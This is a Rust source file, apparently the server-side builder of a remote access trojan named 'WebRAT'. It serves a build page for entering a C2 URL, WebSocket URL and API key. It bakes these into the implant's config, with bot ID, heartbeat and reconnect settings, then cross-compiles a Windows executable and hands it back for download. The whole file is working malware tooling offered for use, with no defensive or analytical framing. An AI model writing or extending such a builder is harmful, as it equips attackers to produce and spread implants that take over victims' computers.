// server/src/build.rs
use axum::{
    extract::{Form, State},
    http::HeaderMap,
    response::{Html, Response},
    Json,
};
use serde::Deserialize;
use std::path::PathBuf;
use std::process::Command;

use crate::api::AppState;

pub async fn build_page() -> Html<&'static str> {
    Html(r#"<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>WebRAT Build</title></head>
<body style="background:#111;color:#eee;font-family:sans-serif;padding:20px;">
<h2>WebRAT — Build</h2>
<form method="post" action="/build/compile">
  <label>Token: <input name="token" size="40"></label><br><br>
  <label>C2 URL: <input name="c2" value="https://your-domain.example" size="40"></label><br><br>
  <label>WS URL: <input name="ws" value="wss://your-domain.example/ws" size="40"></label><br><br>
  <label>API Key: <input name="api_key" value="CHANGE_ME" size="40"></label><br><br>
  <button type="submit">Build exe</button>
</form>
</body></html>"#)
}

#[derive(Deserialize)]
pub struct BuildReq {
    pub token: String,
    pub c2: String,
    pub ws: String,
    pub api_key: String,
}

pub async fn compile(
    State(st): State<AppState>,
    Form(req): Form<BuildReq>,
) -> Json<serde_json::Value> {
    if !crate::auth::check_token(&st, &req.token) {
        return Json(serde_json::json!({"error": "unauthorized"}));
    }

    let manifest = PathBuf::from(env!("CARGO_MANIFEST_DIR"));
    let root = manifest.join("..");

    // записать build_env.rs (вшитые URL)
    let env_rs = format!(
        "pub const C2_URL: &str = \"{}\";\npub const WS_URL: &str = \"{}\";\npub const API_KEY: &str = \"{}\";\n",
        req.c2.replace('"', "\\\""),
        req.ws.replace('"', "\\\""),
        req.api_key.replace('"', "\\\"")
    );
    let _ = std::fs::write(root.join("src").join("build_env.rs"), env_rs);

    // записать config.json (fallback)
    let cfg = serde_json::json!({
        "c2_url": req.c2,
        "ws_url": req.ws,
        "api_key": req.api_key,
        "bot_id": "",
        "reconnect_sec": 10,
        "heartbeat_sec": 30,
        "poll_sec": 2,
    });
    let _ = std::fs::write(root.join("src").join("config.json"), cfg.to_string());

    let out = Command::new("cargo")
        .args(["build", "--release", "--target", "x86_64-pc-windows-gnu"])
        .current_dir(&root)
        .output();

    match out {
        Ok(o) if o.status.success() => {
            let exe_path = root.join("target").join("x86_64-pc-windows-gnu").join("release").join("webrat.exe");
            match std::fs::read(&exe_path) {
                Ok(data) => {
                    use base64::Engine;
                    let b64 = base64::engine::general_purpose::STANDARD.encode(&data);
                    Json(serde_json::json!({"ok": true, "exe": "webrat.exe", "size": data.len(), "data": b64}))
                }
                Err(e) => Json(serde_json::json!({"error": format!("exe not found: {}", e)})),
            }
        }
        Ok(o) => Json(serde_json::json!({"error": String::from_utf8_lossy(&o.stderr)})),
        Err(e) => Json(serde_json::json!({"error": e.to_string()})),
    }
}

pub async fn download_exe() -> Response {
    let manifest = PathBuf::from(env!("CARGO_MANIFEST_DIR"));
    let exe_path = manifest.join("..").join("target").join("x86_64-pc-windows-gnu").join("release").join("webrat.exe");
    match std::fs::read(&exe_path) {
        Ok(data) => {
            let mut res = Response::new(axum::body::Body::from(data));
            res.headers_mut().insert(
                axum::http::header::CONTENT_TYPE,
                axum::http::HeaderValue::from_static("application/octet-stream"),
            );
            res.headers_mut().insert(
                axum::http::header::CONTENT_DISPOSITION,
                axum::http::HeaderValue::from_static("attachment; filename=\"webrat.exe\""),
            );
            res
        }
        Err(_) => Response::builder()
            .status(404)
            .body(axum::body::Body::from("not found"))
            .unwrap(),
    }
}
